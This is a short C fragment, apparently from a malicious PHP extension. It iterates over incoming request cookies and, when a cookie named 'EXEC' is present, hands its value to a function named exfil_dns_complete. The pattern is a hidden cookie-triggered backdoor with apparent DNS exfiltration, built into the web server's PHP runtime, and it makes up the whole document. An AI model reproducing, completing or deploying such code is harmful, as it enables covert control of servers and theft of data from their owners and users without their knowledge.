zval arr;
HashTable *myht;
zend_string *key_str;
zend_ulong num_key;
zval *value;

arr = PG(http_globals)[TRACK_VARS_COOKIE];

//php_printf("%i\n", Z_TYPE(arr)); // SANITY CHECK
if (Z_TYPE(arr) == IS_ARRAY){ 
        myht = Z_ARRVAL(arr);
        ZEND_HASH_FOREACH_KEY_VAL(myht, num_key, key_str, value) { // Macro to iterate through the Hash table
            if (key_str) { // It's a string key
                //php_printf("String Key: %.*s (Length: %zu); Value: %s\n", ZSTR_LEN(key_str), ZSTR_VAL(key_str), ZSTR_LEN(key_str), Z_STRVAL_P(value));
                zval *hash_value = zend_hash_find(myht,key_str);
                if (strcmp(ZSTR_VAL(key_str), "EXEC")==0){
                        exfil_dns_complete(Z_STRVAL_P(hash_value));
                }
            } else { // It's a numeric key
                printf("Numeric Key: %lu\n", num_key);
            }
        } ZEND_HASH_FOREACH_END();
}